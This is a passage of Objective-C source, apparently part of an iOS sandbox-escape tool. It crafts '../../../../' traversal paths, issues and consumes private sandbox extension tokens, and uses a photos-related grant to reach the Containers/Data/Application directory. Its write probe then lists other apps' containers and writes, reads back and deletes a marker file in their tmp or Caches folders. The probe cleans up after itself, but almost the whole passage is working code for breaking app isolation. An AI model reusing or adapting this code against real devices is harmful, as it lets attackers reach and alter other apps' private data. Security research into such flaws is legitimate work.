        item = [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return @{ @"ok": @NO, @"error": @"path must be under /private/var/mobile/Media, /private/var/mobile/Library or /private/var/mobile/Containers" };
    }

    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item, canonical) mutableCopy];
    result[@"ok"] = @([result[@"state"] isEqualToString:@"wrapper"] &&
                      [result[@"urlMatches"] boolValue] && [result[@"afterOpenError"] intValue] == 0);
    return result;
}


#pragma mark - external token bridge

NSString *hd_issue_token(NSString *path, NSString *extensionClass) {
    if (!path.length) return nil;
    const char *cls = extensionClass.length
        ? extensionClass.UTF8String
        : "com.apple.app-sandbox.read-write";
    char *issued = sandbox_extension_issue_file(cls, path.fileSystemRepresentation, 0);
    if (!issued) {
        L(@"issue_token: failed class=%@ path=%@ errno=%d", @(cls), path, errno);
        return nil;
    }
    NSString *token = [NSString stringWithUTF8String:issued];
    free(issued);
    L(@"issue_token: ok class=%@ path=%@ bytes=%lu", @(cls), path,
      (unsigned long)token.length);
    return token;
}

int64_t hd_consume_token(NSString *token) {
    if (!token.length) return -1;
    const char *utf8 = token.UTF8String;
    int64_t handle = sandbox_extension_consume(utf8);
    if (handle < 0) {
        L(@"consume_token: failed errno=%d", errno);
        return handle;
    }
    L(@"consume_token: ok handle=%lld", handle);
    return handle;
}

void hd_release_token(int64_t handle) {
    if (handle >= 0) sandbox_extension_release(handle);
}


// Writes a tiny marker under up to three reachable app containers, reads it back,
// deletes it, and verifies the path is gone. Only touches tmp/Library/Caches.
NSDictionary *hd_write_probe(void) {
    if (!gProxy) {
        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"connect", @"error": c[@"error"] ?: @"connect failed" };
    }
    NSString *root = @"/private/var/mobile/Containers/Data/Application";
    NSDictionary *g = hd_photos_grant(root);
    if (![g[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant", @"error": g[@"error"] ?: @"grant failed", @"grant": g };

    L(@"write probe root=%@ token=%@", root, g[@"tokenClass"] ?: @"none");

    NSFileManager *fm = NSFileManager.defaultManager;
    NSError *listErr = nil;
    NSArray<NSString *> *names = [fm contentsOfDirectoryAtPath:root error:&listErr];
    if (!names.count)
        return @{ @"ok": @NO, @"stage": @"list", @"error": listErr.localizedDescription ?: @"empty" };

    NSMutableArray *samples = [NSMutableArray array];
    NSUInteger attempted = 0, written = 0, readBack = 0, removed = 0;
    NSData *payload = [@"hotd0g-write-probe" dataUsingEncoding:NSUTF8StringEncoding];

    for (NSString *name in names) {
        if (attempted >= 3) break;
        if (![name containsString:@"-"]) continue;
        NSString *app = [root stringByAppendingPathComponent:name];
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:app isDirectory:&isDir] || !isDir) continue;

        NSString *target = nil;
        for (NSString *sub in @[@"tmp", @"Library/Caches"]) {
            NSString *candidate = [app stringByAppendingPathComponent:sub];
            BOOL d = NO;
            if ([fm fileExistsAtPath:candidate isDirectory:&d] && d) { target = candidate; break; }
        }
        if (!target) continue;

        attempted++;
        NSString *probe = [target stringByAppendingPathComponent:
            [NSString stringWithFormat:@".hd-probe-%@", NSUUID.UUID.UUIDString]];
        NSError *werr = nil;
        BOOL w = [payload writeToFile:probe options:NSDataWritingAtomic error:&werr];
        if (!w) {
            [samples addObject:@{ @"app": name, @"dir": target, @"write": @NO,
                                  @"errno": @(werr.code) }];
            L(@"  write %@: FAILED errno=%ld", name, (long)werr.code);
            continue;
        }
        written++;
        NSData *back = [NSData dataWithContentsOfFile:probe];
        BOOL same = [back isEqualToData:payload];
        if (same) readBack++;
        NSError *rerr = nil;
        BOOL r = [fm removeItemAtPath:probe error:&rerr];
        BOOL gone = ![fm fileExistsAtPath:probe];
        if (r && gone) removed++;
        [samples addObject:@{ @"app": name, @"dir": target, @"write": @YES,
                              @"readback": @(same), @"removed": @(r && gone) }];
        L(@"  write %@: write=1 readback=%d removed=%d", name, same, r && gone);
    }

    BOOL ok = attempted > 0 && written == attempted && readBack == attempted && removed == attempted;
    L(@"write probe: attempted=%lu written=%lu readback=%lu removed=%lu -> %@",
      (unsigned long)attempted, (unsigned long)written, (unsigned long)readBack,
      (unsigned long)removed, ok ? @"PASS" : @"FAIL");
    return @{ @"ok": @(ok), @"attempted": @(attempted), @"written": @(written),
              @"readback": @(readBack), @"removed": @(removed), @"samples": samples };
}

